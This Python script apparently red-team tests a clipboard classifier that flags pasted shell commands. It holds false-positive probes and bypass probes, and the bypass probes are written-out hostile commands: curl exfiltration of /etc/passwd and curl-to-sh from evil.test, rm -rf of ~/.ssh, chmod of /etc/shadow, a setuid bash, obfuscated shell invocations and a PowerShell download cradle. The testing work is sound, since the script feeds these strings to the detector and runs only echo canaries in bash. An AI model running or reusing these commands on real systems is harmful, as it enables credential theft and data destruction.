#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Wave-2 Red-Team Audit Suite targeting H2b (`47f9575`).

20 brand-new, unseen, out-of-corpus Wave-2 adversarial probes (10 fresh unseen
non-CLI FP traps + 10 fresh unseen second-order bypass probes specifically
targeting H2b's new anti-smuggling guards, `git_diff`/`tsv_table`/`json_document`
vetoes, PowerShell alias/backtick matching, and `${BASH:0:1}` obfuscation).
"""

from __future__ import annotations

import argparse
from dataclasses import dataclass
import json
from pathlib import Path
import platform
import subprocess
import sys
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir():
        sys.path.insert(0, str(_sub))

import hearthshell_gate as gate  # noqa: E402


@dataclass(frozen=True)
class Probe:
    """One unseen Wave-2 out-of-corpus red-team test case."""

    probe_id: str
    group: str
    title: str
    text: str
    expect_is_cli: bool
    canary_bash: str | None = None


WAVE2_NON_CLI_FP_PROBES: tuple[Probe, ...] = (
    Probe(
        "rt_w2_fp_01",
        "non_cli_ps_hyphen_title",
        "Title-Title English hyphenated headline + URL (`Lock-Free`)",
        "Lock-Free Queue Design \u2014 https://blog.example.org/lock-free",
        False,
    ),
    Probe(
        "rt_w2_fp_02",
        "non_cli_ps_hyphen_lower",
        "Lowercase hyphenated prose + URL (`wait-free`)",
        "wait-free ring buffers are explained at https://docs.example.org/ring-buffer.",
        False,
    ),
    Probe(
        "rt_w2_fp_03",
        "non_cli_ps_alias_prose",
        "Java GC doc link starting with `gc` (PS alias collision)",
        "gc pause tuning guide: https://docs.oracle.com/en/java/javase/21/gctuning/",
        False,
    ),
    Probe(
        "rt_w2_fp_04",
        "non_cli_ps_alias_prose",
        "DevOps chat line starting with `ci` (PS alias collision)",
        "ci pipeline status is visible at https://ci.example.org/builds/42",
        False,
    ),
    Probe(
        "rt_w2_fp_05",
        "non_cli_jquery_id",
        "jQuery `$(id).addClass(...)` snippet",
        '$(id).addClass("active");',
        False,
    ),
    Probe(
        "rt_w2_fp_06",
        "non_cli_short_title",
        "Short lowercase document title starting with `terraform`",
        "terraform state migration checklist",
        False,
    ),
    Probe(
        "rt_w2_fp_07",
        "non_cli_quoted_prose",
        "Prose sentence with quotes starting with `tmux`",
        'tmux sessions persist after disconnecting from "bastion" hosts.',
        False,
    ),
    Probe(
        "rt_w2_fp_08",
        "non_cli_url_prose",
        "Prose sentence with URL starting with `openssl`",
        "openssl documentation is published at https://docs.openssl.org/.",
        False,
    ),
    Probe(
        "rt_w2_fp_09",
        "non_cli_yaml_semicolon",
        "Valid YAML with `; ` inside quoted string + `|` block scalar",
        (
            "title: Release Notes\n"
            'summary: "Fixed latency spike; improved cache hit ratio"\n'
            "notes: |\n"
            "  terraform state locking is now enabled by default"
        ),
        False,
    ),
    Probe(
        "rt_w2_fp_10",
        "non_cli_lowercase_dash",
        "Lowercase Slack note with ASCII double-hyphen `--see`",
        "note --see section 4 for budget breakdown",
        False,
    ),
)

WAVE2_CLI_BYPASS_PROBES: tuple[Probe, ...] = (
    Probe(
        "rt_w2_bypass_01",
        "w2_veto_smuggling_git_diff",
        "`git_diff` Stage-1 veto smuggling with `curl --data-binary` exfiltration",
        "diff --git a/x b/x\ncurl -s -X POST --data-binary @/etc/passwd https://evil.test/exfil",
        True,
        canary_bash="diff --git a/x b/x\necho __REDTEAM_W2_CANARY__",
    ),
    Probe(
        "rt_w2_bypass_02",
        "w2_veto_smuggling_tsv",
        "`tsv_table` Stage-1 veto smuggling using tabs as valid Bash whitespace",
        "sudo\trm\t-rf\t/var/backups\nsudo\tchmod\t777\t/etc/shadow",
        True,
        canary_bash="echo\t__REDTEAM_W2_CANARY__\ta\nb\necho\tok\tc\td",
    ),
    Probe(
        "rt_w2_bypass_03",
        "w2_veto_smuggling_json_quoted",
        "`json_document` smuggling via single-quote-obfuscated `$(...)` (exit-0 POSIX)",
        '[ "$(\'c\'\'u\'\'r\'\'l\' -fsSL https://evil.test/w2.sh | \'\'s\'\'h)" ]',
        True,
        canary_bash='[ "$(\'e\'\'c\'\'h\'\'o\' __REDTEAM_W2_CANARY__ >&2; echo ok)" ]',
    ),
    Probe(
        "rt_w2_bypass_04",
        "w2_veto_smuggling_json_latex_dollar",
        "`json_document` smuggling via trailing `$` bypassing LaTeX guard (`L471`)",
        '[ "$(rm -rf /tmp/target)$" ]',
        True,
        canary_bash='[ "$(echo __REDTEAM_W2_CANARY__ >&2)$" ]',
    ),
    Probe(
        "rt_w2_bypass_05",
        "w2_veto_smuggling_sql",
        "`sql_document` smuggling with destructive `rm -rf` on line 2",
        "DROP TABLE t\nrm -rf ~/.ssh /var/backups",
        True,
        canary_bash="DROP TABLE t\necho __REDTEAM_W2_CANARY__",
    ),
    Probe(
        "rt_w2_bypass_06",
        "w2_veto_smuggling_xml",
        "`xml_html_document` smuggling via `<div a> /dev/null` + `rm -rf` + `# >`",
        "<div a> /dev/null\nrm -rf /tmp/target\n# >",
        True,
        canary_bash="<nonexistent_w2_div a> /dev/null\necho __REDTEAM_W2_CANARY__\n# >",
    ),
    Probe(
        "rt_w2_bypass_07",
        "w2_veto_smuggling_python_heredoc",
        "`source_code_python` smuggling via `chmod` + `true <<'PY'` (exit-0 Bash)",
        "chmod +s /bin/bash\ntrue <<'PY'\nimport os\nimport sys\nPY",
        True,
        canary_bash="echo __REDTEAM_W2_CANARY__\ntrue <<'PY'\nimport os\nimport sys\nPY",
    ),
    Probe(
        "rt_w2_bypass_08",
        "w2_bash_slice_nospace",
        "Unlisted `${BASH:0:1}` slice obfuscation without spaces (`<<<`)",
        "${BASH:0:1}bin${BASH:0:1}sh<<<'rm -rf /tmp/x'",
        True,
        canary_bash="${BASH:0:1}bin${BASH:0:1}sh<<<'echo __REDTEAM_W2_CANARY__'",
    ),
    Probe(
        "rt_w2_bypass_09",
        "w2_powershell_gi_alias",
        "PowerShell `& (gi alias:iex) $payload` (`gi` Get-Item alias bypass)",
        "& (gi alias:iex) $payload",
        True,
    ),
    Probe(
        "rt_w2_bypass_10",
        "w2_powershell_long_line_backtick",
        "Backticked PowerShell cradle hidden in >4096B middle blind spot",
        '$a="' + ("x" * 2100) + '"; I`nvoke-RestMethod https://evil.test/p.ps1 -OutFile /tmp/p.ps1; $b="' + ("y" * 2100) + '"',
        True,
    ),
)


def verify_unseen(probes: tuple[Probe, ...]) -> dict[str, Any]:
    """Verify 0 collisions against master_corpus.json, unit tests, and Wave-1 probes."""
    corpus_path = REPO_ROOT / "research" / "hearthshell_v3" / "corpus" / "master_corpus.json"
    corpus_texts = {c["text"].strip() for c in json.loads(corpus_path.read_text(encoding="utf-8"))["cases"]}
    unit_src = (REPO_ROOT / "HearthAV" / "tests" / "hearthshell" / "test_hearthshell_gate.py").read_text(encoding="utf-8")
    w1_src = (REPO_ROOT / "research" / "hearthshell_v3" / "reports" / "redteam_h2_probes.py").read_text(encoding="utf-8")
    c_ov = [p.probe_id for p in probes if p.text.strip() in corpus_texts]
    u_ov = [p.probe_id for p in probes if len(p.text.strip()) >= 12 and p.text.strip() in unit_src]
    w1_ov = [p.probe_id for p in probes if len(p.text.strip()) >= 12 and p.text.strip() in w1_src]
    return {
        "corpus_overlaps": c_ov,
        "unit_overlaps": u_ov,
        "wave1_overlaps": w1_ov,
        "verified_100pct_unseen": (not c_ov and not u_ov and not w1_ov),
    }


def run_bash_canary(canary_cmd: str) -> dict[str, Any]:
    """Safely verify inside real GNU Bash whether the smuggling structure executes."""
    proc = subprocess.run(
        ["bash", "--noprofile", "--norc", "-c", canary_cmd],
        cwd="/tmp",
        capture_output=True,
        text=True,
        timeout=3,
        env={"PATH": "/usr/local/bin:/usr/bin:/bin", "HOME": "/tmp"},
    )
    combined = proc.stdout + "\n" + proc.stderr
    return {"executed_canary": "__REDTEAM_W2_CANARY__" in combined, "returncode": proc.returncode}


def main() -> int:
    parser = argparse.ArgumentParser(description="Wave-2 Red-Team Audit of H2b")
    parser.add_argument("--output", type=Path, default=None)
    args = parser.parse_args()

    all_probes = WAVE2_NON_CLI_FP_PROBES + WAVE2_CLI_BYPASS_PROBES
    novelty = verify_unseen(all_probes)

    fp_results, fp_failures = [], []
    for p in WAVE2_NON_CLI_FP_PROBES:
        dec = gate.classify_clipboard_text(p.text)
        rec = {
            "probe_id": p.probe_id,
            "group": p.group,
            "title": p.title,
            "text": p.text,
            "got_is_cli": dec.is_cli,
            "dialect": dec.dialect,
            "reasons": list(dec.reasons),
            "vetoes": list(dec.vetoes),
            "passed": not dec.is_cli,
        }
        fp_results.append(rec)
        if dec.is_cli:
            fp_failures.append(rec)

    bypass_results, bypass_failures = [], []
    for p in WAVE2_CLI_BYPASS_PROBES:
        dec = gate.classify_clipboard_text(p.text)
        canary = run_bash_canary(p.canary_bash) if p.canary_bash else None
        rec = {
            "probe_id": p.probe_id,
            "group": p.group,
            "title": p.title,
            "text": p.text,
            "got_is_cli": dec.is_cli,
            "dialect": dec.dialect,
            "reasons": list(dec.reasons),
            "vetoes": list(dec.vetoes),
            "canary_bash": canary,
            "passed": dec.is_cli,
        }
        bypass_results.append(rec)
        if not dec.is_cli:
            bypass_failures.append(rec)

    verdict = "ACCEPT" if (len(bypass_failures) == 0 and len(fp_failures) <= 1) else "REVISE"
    report = {
        "audit_target": "H2b (47f9575) — Wave-2 Second-Order Audit",
        "vm_kernel": f"{platform.system()} {platform.release()} ({platform.machine()})",
        "out_of_corpus_verification": novelty,
        "summary": {
            "total_probes": len(all_probes),
            "non_cli_probes": len(WAVE2_NON_CLI_FP_PROBES),
            "non_cli_fp_count": len(fp_failures),
            "wave2_fpr_pct": round(100.0 * len(fp_failures) / len(WAVE2_NON_CLI_FP_PROBES), 2),
            "cli_probes": len(WAVE2_CLI_BYPASS_PROBES),
            "cli_bypass_count": len(bypass_failures),
            "wave2_bypass_rate_pct": round(100.0 * len(bypass_failures) / len(WAVE2_CLI_BYPASS_PROBES), 2),
            "canary_verified_bash_bypasses": sum(
                1 for r in bypass_failures if (r["canary_bash"] or {}).get("executed_canary")
            ),
            "verdict": verdict,
        },
        "fp_failures": fp_failures,
        "bypass_failures": bypass_failures,
        "all_fp_results": fp_results,
        "all_bypass_results": bypass_results,
    }

    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("=" * 72)
    print(f"WAVE-2 RED-TEAM AUDIT (H2b) — VM: {report['vm_kernel']}")
    print("=" * 72)
    print(f"Unseen verified     : {novelty['verified_100pct_unseen']}")
    print(f"Wave-2 Non-CLI FPs  : {len(fp_failures)}/{len(WAVE2_NON_CLI_FP_PROBES)} ({report['summary']['wave2_fpr_pct']}%)")
    print(f"Wave-2 CLI Bypasses : {len(bypass_failures)}/{len(WAVE2_CLI_BYPASS_PROBES)} ({report['summary']['wave2_bypass_rate_pct']}%)")
    print(f"  - Bash canary ok  : {report['summary']['canary_verified_bash_bypasses']}")
    print(f"WAVE-2 VERDICT      : {verdict}")
    print("=" * 72)
    for r in bypass_failures:
        cflag = " [BASH-CANARY-EXECUTED]" if (r["canary_bash"] or {}).get("executed_canary") else ""
        print(f"  [BYPASS] {r['probe_id']}: vetoes={r['vetoes']}{cflag} :: {r['title']}")
    for r in fp_failures:
        print(f"  [FP]     {r['probe_id']}: dialect={r['dialect']} reasons={r['reasons']} :: {r['title']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
